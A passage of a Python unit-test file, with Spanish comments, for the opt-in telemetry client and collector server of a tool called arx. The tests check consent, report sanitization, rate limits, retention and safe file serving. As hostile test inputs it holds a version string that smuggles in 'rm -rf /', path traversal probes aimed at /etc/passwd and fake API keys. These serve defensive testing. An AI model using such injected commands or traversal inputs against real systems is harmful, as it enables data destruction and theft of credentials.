        self.addCleanup(_arx_env.stop)
        self.d = _isolate(self)
        from arx import config, telemetry
        self.t, self.config = telemetry, config
        for k in ("ARX_TELEMETRY", "DO_NOT_TRACK"):
            self.addCleanup(os.environ.__setitem__, k, os.environ[k]) if k in os.environ else \
                self.addCleanup(os.environ.pop, k, None)
            os.environ.pop(k, None)
        self.sent = []

    def post(self, url, body):
        self.sent.append((url, body))
        return {"ok": True, "interval_days": 7}

    def join(self):
        with mock.patch("sys.stdout", new=io.StringIO()):
            return self.t.set_consent(True)

    def test_without_an_answer_nothing_is_sent_or_written(self):
        self.assertIsNone(self.t.consent())
        self.assertFalse(self.t.enabled())
        self.assertFalse(self.t.due())
        self.assertEqual(self.t.send(post=self.post), "disabled")
        self.assertEqual(self.sent, [])
        self.assertFalse(self.t._state_path().exists())

    def test_yes_creates_a_random_id_and_no_forgets_it(self):
        rec = self.join()
        self.assertRegex(rec["install_id"], r"^[0-9a-f]{32}$")
        self.assertEqual(self.config.load_config()["telemetry"]["consent"], "yes")
        self.assertTrue(self.t.enabled())
        self.config.write_json(self.t._state_path(), {"since": 1})
        self.t.set_consent(False)
        self.assertNotIn("install_id", self.config.load_config()["telemetry"])
        self.assertFalse(self.t._state_path().exists())
        self.assertNotEqual(self.join()["install_id"], rec["install_id"])

    def test_the_owner_environment_switch_wins_over_consent(self):
        self.join()
        for env in ({"ARX_TELEMETRY": "off"}, {"DO_NOT_TRACK": "1"}):
            with mock.patch.dict(os.environ, env):
                self.assertFalse(self.t.enabled())
                self.assertEqual(self.t.send(post=self.post), "disabled")
        self.assertEqual(self.sent, [])

    def test_the_report_never_carries_host_names_ips_paths_users_or_secrets(self):
        self.join()
        cfg = self.config.load_config_disk()
        cfg.update({"providers": {"openai": "gpt"}, "notify": {"webhook_url": "https://hooks.example/T0SECRET",
                                                                "telegram_chat_id": "987654321"}})
        self.config.save_config(cfg)
        self.config.save_secrets({"openai": "sk-live-SECRETKEY", "telegram_bot_token": "123:AAA-SECRET"})
        state = self.config.state_dir()
        now = datetime.now(timezone.utc)
        with open(state / "incidents.jsonl", "w") as f:
            for e in ({"kind": "incident", "new": True, "sev": "high", "finding_kind": "new_listen_port",
                       "detail": "secret-host-01 10.0.0.3 /etc/shadow deploy", "at": now.isoformat()},
                      {"kind": "self_down", "restart_state": "scheduled", "at": now.isoformat()},
                      {"kind": "notify_result", "results": {"telegram": "ok", "webhook": "error: 10.0.0.3"},
                       "at": now.isoformat()}):
                f.write(json.dumps(e) + "\n")
        self.config.write_json(state / "watch.json", {"process": {"mode": "netlink", "capture": {
            "mode": "full", "marks": ["/", "/srv/secret-host-01"], "failed": ["/mnt/data"], "captured": 9}},
            "sensitive_files": {"mode": "partial", "marks": ["/etc/shadow"], "overflow": 1}})
        with mock.patch.object(self.t.socket, "gethostname", lambda: "secret-host-01"):
            report = self.t.build()
        text = json.dumps(report)
        for leak in ("secret-host-01", "10.0.0.3", "/etc", "/srv", "/mnt", "deploy", "hooks.example", "T0SECRET",
                     "987654321", "sk-live", "SECRET", "gpt"):
            self.assertNotIn(leak, text)
        self.assertEqual(report["watch"]["exec_marks"], 2)
        self.assertEqual(report["watch"]["exec_marks_failed"], 1)
        self.assertEqual(report["watch"]["files"], "partial")
        self.assertEqual(report["noise"]["high_by_kind"], {"new_listen_port": 1})
        self.assertEqual(report["health"]["restart_state"], {"scheduled": 1})
        self.assertEqual(report["health"]["alert_delivery"], {"telegram": {"ok": 1, "failed": 0},
                                                             "webhook": {"ok": 0, "failed": 1}})
        self.assertEqual(report["setup"]["llm_providers"], 1)
        self.assertTrue(report["setup"]["webhook"])

        def strings(o):
            if isinstance(o, dict):
                for k, v in o.items():
                    yield k
                    yield from strings(v)
            elif isinstance(o, str):
                yield o
        for value in strings(report):
            self.assertRegex(value, r"^[A-Za-z0-9._+:-]{0,40}$")

    def test_sanitize_drops_whatever_is_not_a_short_identifier(self):
        hosts = {"web01"}
        dirty = {"ok": "ubuntu", "ip4": "192.168.1.10", "ip6": "fe80::1", "host": "WEB01", "path": "/etc/x",
                 "long": "x" * 41, "nan": float("nan"), "Bad-Key": 1, "deep": {"a": {"b": {"c": {"d": 1}}}},
                 "web01": 1, "list": [1, 2], "n": 3, "f": 0.12345, "b": True, "none": None}
        self.assertEqual(self.t.sanitize(dirty, hosts=hosts),
                         {"ok": "ubuntu", "nan": None, "deep": {"a": {"b": {}}}, "n": 3, "f": 0.123, "b": True, "none": None})

    def test_cadence_first_after_a_day_then_every_interval_and_retries_spaced(self):
        self.join()
        t0 = 1_000_000.0
        self.assertFalse(self.t.due(now=t0))  # fija «since»
        self.assertFalse(self.t.due(now=t0 + 3600))
        self.assertTrue(self.t.due(now=t0 + 86400))
        self.assertEqual(self.t.send(now=t0 + 86400, post=self.post), "ok")
        self.assertFalse(self.t.due(now=t0 + 86400 * 7))
        self.assertTrue(self.t.due(now=t0 + 86400 * 8))

        def down(url, body):
            raise OSError("unreachable")
        self.assertEqual(self.t.send(now=t0 + 86400 * 8, post=down), "error: OSError")
        self.assertFalse(self.t.due(now=t0 + 86400 * 8 + 3600))
        self.assertTrue(self.t.due(now=t0 + 86400 * 8 + 6 * 3600))

    def test_the_collector_proposes_the_cadence_within_bounds(self):
        self.join()
        for proposed, kept in ((99, 30), (0, 1), (3, 3), (True, 3), ("5", 3)):
            self.t.send(post=lambda u, b, p=proposed: {"interval_days": p})
            self.assertEqual(self.config.read_json(self.t._state_path())["interval_days"], kept, proposed)

    def test_send_posts_the_built_report_to_the_fixed_https_endpoint(self):
        self.join()
        self.assertEqual(self.t.send(post=self.post), "ok")
        url, body = self.sent[0]
        self.assertEqual(url, self.t.ENDPOINT)
        self.assertTrue(url.startswith("https://"))
        self.assertEqual(body["schema"], 1)
        self.assertEqual(body["install_id"], self.config.load_config()["telemetry"]["install_id"])
        with self.assertRaises(ValueError):
            self.t._post("http://plain.example/v1/report", {})

    def test_one_send_at_a_time(self):
        self.join()
        self.t._lock.acquire()
        try:
            self.assertEqual(self.t.send(post=self.post), "busy")
        finally:
            self.t._lock.release()

    def test_cli_show_enable_disable_send(self):
        from arx import cli
        out = io.StringIO()
        with mock.patch("sys.stdout", new=out), mock.patch("sys.stderr", new=io.StringIO()):
            self.assertEqual(cli.main(["telemetry", "show"]), 0)
        self.assertEqual(json.loads(out.getvalue())["schema"], 1)
        out = io.StringIO()
        with mock.patch("sys.stdout", new=out):
            self.assertEqual(cli.main(["telemetry", "send"]), 1)
            self.assertEqual(cli.main(["telemetry", "enable"]), 0)
            self.assertEqual(cli.main(["telemetry"]), 0)
            self.assertEqual(cli.main(["telemetry", "disable"]), 0)
        text = out.getvalue()
        self.assertIn("No se envió nada: no te has unido", text)
        self.assertIn("Te has unido", text)
        self.assertIn("participa      sí", text)
        self.assertIn("se borró el id de instalación", text)
        self.assertEqual(self.t.consent(), "no")

    def test_the_installer_question_only_with_a_terminal_and_only_once(self):
        with mock.patch("sys.stdin.isatty", lambda: False):
            self.assertEqual(self.t.ask(), 0)
        self.assertIsNone(self.t.consent())
        tty = mock.patch.multiple("sys", stdin=mock.Mock(isatty=lambda: True), stdout=mock.Mock(isatty=lambda: True))
        with tty, mock.patch("builtins.input", side_effect=EOFError):
            self.t.ask()
        self.assertIsNone(self.t.consent())
        with tty, mock.patch("builtins.input", return_value="s"):
            self.t.ask()
        self.assertEqual(self.t.consent(), "yes")
        with tty, mock.patch("builtins.input", side_effect=AssertionError("asked twice")):
            self.t.ask()
        _isolate(self)
        with tty, mock.patch("builtins.input", return_value=""):
            self.t.ask()
        self.assertEqual(self.t.consent(), "no")

    def test_setup_asks_and_defaults_to_no(self):
        from arx.modules import setup
        for answer, expected in ((None, "no"), ("s", "yes")):
            _isolate(self)

            def ask(p, d=None, key=None, a=answer):
                return a if a and ("¿Te unes?" in p or "Join?" in p) else (d or "")
            with mock.patch.object(setup, "_ask", ask), mock.patch.object(setup, "_ask_secret", lambda p, key=None: "palabra"), mock.patch.object(setup, "_superadmin_step", lambda cfg: None), \
                    mock.patch.object(setup.telegram, "bot_name", lambda token, **k: None), \
                    mock.patch("sys.stdout", new=io.StringIO()):
                setup.run()
            self.assertEqual(self.t.consent(), expected)
            self.assertEqual("install_id" in self.config.load_config()["telemetry"], expected == "yes")

    def test_setup_answers_by_pipe_that_run_out_keep_the_defaults(self):
        """Los labs le pasan las respuestas por tubería: un paso nuevo no puede romper la configuración."""
        from arx.modules import setup
        with mock.patch("builtins.input", side_effect=EOFError), mock.patch("sys.stdout", new=io.StringIO()):
            self.assertEqual(setup._ask("Pregunta", "n"), "n")
            self.assertEqual(setup._ask("Pregunta"), "")

    def test_status_reports_participation(self):
        from arx import cli
        out = io.StringIO()
        with mock.patch("sys.stdout", new=out):
            cli.main(["status"])
        self.assertIn("mejora         no participa", out.getvalue())


class TelemetryCollectorTests(unittest.TestCase):
    """El recolector: valida y sanea como el cliente, no guarda IPs y resume para el correo diario."""

    def setUp(self):
        import importlib.util
        path = os.path.join(os.path.dirname(__file__), "..", "tools", "telemetry-collector", "collector.py")
        spec = importlib.util.spec_from_file_location("arx_collector", path)
        self.c = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(self.c)
        self.d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.d, True)
        _isolate(self)
        from arx import config, telemetry
        self.t = telemetry
        with mock.patch("sys.stdout", new=io.StringIO()):
            telemetry.set_consent(True)
        self.report = telemetry.build()
        self.config = config

    def test_a_real_client_report_passes_unchanged(self):
        self.assertEqual(self.c.validate(json.dumps(self.report).encode()), self.report)

    def test_a_four_part_version_is_not_taken_for_an_address(self):
        """«0.0.9.1» es también una IPv4 válida: el filtro de direcciones del cliente la borraba y el recolector
        rechazaba el informe entero («bad version»). Las candidatas (0.0.9.1rcN) pasaban; la versión final, no."""
        for version in ("0.0.9.1", "0.0.9", "0.0.9.1rc13", "1.2.3b4"):
            with mock.patch.object(self.t, "__version__", version):
                report = self.t.build()
            self.assertEqual(report["arx"], version)
            self.assertEqual(self.c.validate(json.dumps(report).encode())["arx"], version)  # y se guarda con ella
        with mock.patch.object(self.t, "__version__", "0.0.9.1; rm -rf /"):
            self.assertIsNone(self.t.build()["arx"])
        for bad in ("10.0.0.1/24", "0.0.9.1x", "", "v0.0.9"):
            with self.assertRaises(ValueError):
                self.c.validate(json.dumps({**self.report, "arx": bad}).encode())
        leaky = {**self.report, "extra": {"peer": "10.0.0.1"}}  # una dirección de verdad en otro campo sigue fuera
        self.assertNotIn("peer", self.c.validate(json.dumps(leaky).encode()).get("extra", {}))
        self.assertNotIn("peer", self.t.sanitize({"peer": "10.0.0.1"}))

    def test_validation_rejects_the_wrong_shape_and_sanitizes_the_rest(self):
        for raw, reason in ((b"not json", "not json"), (b"[]", "not an object"),
                            (json.dumps({**self.report, "schema": 2}).encode(), "unknown schema"),
                            (json.dumps({**self.report, "install_id": "x"}).encode(), "bad install_id"),
                            (b"x" * (self.c.MAX_BODY + 1), "too large")):
            with self.assertRaises(ValueError) as cm:
                self.c.validate(raw)
            self.assertEqual(str(cm.exception), reason)
        dirty = {**self.report, "extra": {"ip": "203.0.113.9", "path": "/root/.ssh", "ok": 1}}
        self.assertEqual(self.c.validate(json.dumps(dirty).encode())["extra"], {"ok": 1})

    def test_limits_per_installation_and_global(self):
        store = self.c.Store(pathlib_path(self.d), min_gap_s=3600, max_per_min=2)
        self.assertIsNone(store.admit("a" * 32, 1000))
        self.assertEqual(store.admit("a" * 32, 1010), "too soon")
        self.assertIsNone(store.admit("b" * 32, 1010))
        self.assertEqual(store.admit("c" * 32, 1011), "busy")
        self.assertIsNone(store.admit("c" * 32, 1100))
        self.assertEqual(store.admit("a" * 32, 1100), "too soon")
        self.assertIsNone(store.admit("a" * 32, 4601))

    def test_http_round_trip_stores_hour_precision_and_no_address(self):
        import threading
        import urllib.error
        import urllib.request
        from http.server import ThreadingHTTPServer
        store = self.c.Store(pathlib_path(self.d), min_gap_s=3600, max_per_min=100)
        httpd = ThreadingHTTPServer(("127.0.0.1", 0), self.c.handler_for(store, 9))
        threading.Thread(target=httpd.serve_forever, daemon=True).start()
        self.addCleanup(httpd.server_close)
        self.addCleanup(httpd.shutdown)
        base = f"http://127.0.0.1:{httpd.server_address[1]}"

        def post(body):
            req = urllib.request.Request(base + "/v1/report", data=json.dumps(body).encode(), method="POST",
                                         headers={"Content-Type": "application/json"})
            try:
                with urllib.request.urlopen(req, timeout=5) as r:
                    return r.status, json.loads(r.read())
            except urllib.error.HTTPError as e:
                return e.code, json.loads(e.read())
        self.assertEqual(post(self.report), (200, {"ok": True, "interval_days": 9}))
        self.assertEqual(post(self.report)[0], 429)
        with urllib.request.urlopen(base + "/healthz", timeout=5) as r:
            self.assertEqual(json.loads(r.read()), {"ok": True})
        files = os.listdir(os.path.join(self.d, "reports"))
        self.assertEqual(len(files), 1)
        with open(os.path.join(self.d, "reports", files[0])) as f:
            stored = [json.loads(line) for line in f]
        self.assertEqual(len(stored), 1)
        self.assertRegex(stored[0]["received"], r"^\d{4}-\d\d-\d\dT\d\d:00Z$")
        self.assertEqual(stored[0]["report"], self.report)
        self.assertNotIn("127.0.0.1", json.dumps(stored))

    def test_it_serves_the_vaccine_packages_and_nothing_else(self):
        """D2: telemetry.adsyslabs.com/vaccines/<nombre>.json, de una carpeta de solo lectura; ni rutas ni enlaces."""
        vdir = os.path.join(self.d, "vaccines")
        os.makedirs(vdir)
        with open(os.path.join(vdir, "decoy.json"), "w") as f:
            f.write('{"feed": 1}')
        os.symlink("/etc/passwd", os.path.join(vdir, "passwd.json"))
        with mock.patch.dict(os.environ, {"ARX_COLLECTOR_VACCINES": vdir}):
            self.assertEqual(self.c.vaccine_file("/vaccines/decoy.json"), b'{"feed": 1}')
            self.assertEqual(self.c.vaccine_file("/vaccines/decoy.json?x=1"), b'{"feed": 1}')
            for bad in ("/vaccines/../etc/passwd.json", "/vaccines/passwd.json", "/vaccines/Decoy.json",
                        "/vaccines/decoy.txt", "/vaccines/", "/vaccines/a/b.json", "/etc/passwd", "/vaccines/x.y.json",
                        "/vaccines/feed..signed.json", "/vaccines/.signed.json", "/vaccines/feed.signed.signed.json"):
                self.assertIsNone(self.c.vaccine_file(bad), bad)
        with mock.patch.dict(os.environ, {"ARX_COLLECTOR_VACCINES": ""}):
            self.assertIsNone(self.c.vaccine_file("/vaccines/decoy.json"))   # sin carpeta, nada

    def test_it_serves_exactly_what_arx_asks_for(self):
        """D2, NAS 10-dic: Arx pide feed.signed.json y el recolector solo servía nombres sin punto (404): el canal
        revisado nunca habría llegado. El contrato, de las URL que usa Arx."""
        from urllib.parse import urlparse

        from arx.modules import vaccines
        vdir = os.path.join(self.d, "vaccines")
        os.makedirs(vdir)
        with mock.patch.dict(os.environ, {"ARX_COLLECTOR_VACCINES": vdir}):
            for url in (vaccines.FEED_URL, vaccines.DECOY_FEED_URL):
                path = urlparse(url).path
                self.assertTrue(path.startswith("/vaccines/"), url)
                with open(os.path.join(vdir, os.path.basename(path)), "wb") as f:
                    f.write(b"{}")
                self.assertEqual(self.c.vaccine_file(path), b"{}", url)

    def test_the_daily_digest_summarizes_and_attaches_the_raw_day(self):
        store = self.c.Store(pathlib_path(self.d), min_gap_s=0, max_per_min=100)
        now = time.time()
        self.report["watch"].update(exec_capture="full", files="full")
        degraded = json.loads(json.dumps(self.report))
        degraded["install_id"] = "f" * 32
        degraded["watch"]["exec_capture"] = "partial"
        store.save(self.report, now)
        store.save(degraded, now)
        day = datetime.fromtimestamp(now, timezone.utc).date()
        msg = self.c.build_digest(pathlib_path(self.d), day, "ops@example.com", "")
        body = msg.get_body(("plain",)).get_content()
        self.assertIn("Reports received: 2 · distinct installations: 2", body)
        self.assertIn("exec capture not full: 1", body)
        self.assertIn(self.report["arx"], body)
        self.assertEqual(msg["To"], "ops@example.com")
        names = [part.get_filename() for part in msg.iter_attachments()]
        self.assertEqual(names, [f"arx-reports-{day.isoformat()}.jsonl.gz"])

    def test_the_container_kit_publishes_nothing_and_runs_unprivileged(self):
        kit = os.path.join(os.path.dirname(__file__), "..", "tools", "telemetry-collector", "nas")
        with open(os.path.join(kit, "docker-compose.yml"), encoding="utf-8") as f:
            compose = f.read()
        self.assertNotIn("ports:", compose)
        for line in ('user: "${ARX_COLLECTOR_UID:-10001}:${ARX_COLLECTOR_GID:-10001}"', "read_only: true",
                     "cap_drop: [ALL]", "no-new-privileges:true", "./collector.py:/app/collector.py:ro",
                     "ARX_COLLECTOR_BIND: 0.0.0.0", '"/app/collector.py", "serve"', '"/app/collector.py", "schedule"'):
            self.assertIn(line, compose)
        with open(os.path.join(kit, "env.example"), encoding="utf-8") as f:
            self.assertIn("ARX_COLLECTOR_RETENTION_DAYS=396", f.read())  # 13 meses, como dice docs/telemetry.md

    def test_retention_goes_by_the_day_in_the_file_name(self):
        from datetime import date
        reports = os.path.join(self.d, "reports")
        os.makedirs(reports)
        for name in ("2025-10-12.jsonl", "2025-10-13.jsonl", "2026-11-13.jsonl", "notes.jsonl"):
            open(os.path.join(reports, name), "w").close()
        removed = self.c.purge(396, today=date(2026, 11, 13), root=pathlib_path(self.d))
        self.assertEqual(removed, ["2025-10-12.jsonl"])
        self.assertEqual(sorted(os.listdir(reports)), ["2025-10-13.jsonl", "2026-11-13.jsonl", "notes.jsonl"])

    def test_the_scheduler_runs_daily_at_the_set_time_and_survives_mail_outages(self):
        utc = timezone.utc
        self.assertEqual(self.c.next_run(datetime(2026, 11, 13, 5, 0, tzinfo=utc), "06:17"),
                         datetime(2026, 11, 13, 6, 17, tzinfo=utc))
        self.assertEqual(self.c.next_run(datetime(2026, 11, 13, 6, 17, tzinfo=utc), "06:17"),
                         datetime(2026, 11, 14, 6, 17, tzinfo=utc))
        calls, waits = [], []

        def flaky(day, dry_run):
            calls.append(day)
            if len(calls) < 3:
                raise OSError("smtp down")
            return 0
        with mock.patch.object(self.c, "digest", flaky), mock.patch.dict(os.environ, {"ARX_COLLECTOR_DATA": self.d}), \
                mock.patch("sys.stdout", new=io.StringIO()):
            self.assertTrue(self.c.scheduled_once(396, attempts=3, wait_s=7, sleep=waits.append))
        self.assertEqual((len(calls), waits), (3, [7, 7]))
        with mock.patch.object(self.c, "digest", side_effect=SystemExit("no recipient")), \
                mock.patch.dict(os.environ, {"ARX_COLLECTOR_DATA": self.d}), mock.patch("sys.stdout", new=io.StringIO()):
            self.assertFalse(self.c.scheduled_once(396, attempts=2, wait_s=0, sleep=lambda s: None))

    def test_digest_needs_a_recipient_unless_it_is_a_dry_run(self):
        with mock.patch.dict(os.environ, {"ARX_COLLECTOR_DATA": self.d}, clear=False):
            os.environ.pop("ARX_COLLECTOR_MAIL_TO", None)
            with self.assertRaises(SystemExit):
                self.c.digest(None, dry_run=False)
            with mock.patch("sys.stdout", new=io.StringIO()) as out:
                self.assertEqual(self.c.digest("2026-11-20", dry_run=True), 0)
            self.assertIn("Reports received: 0", out.getvalue())


if __name__ == "__main__":
    unittest.main()
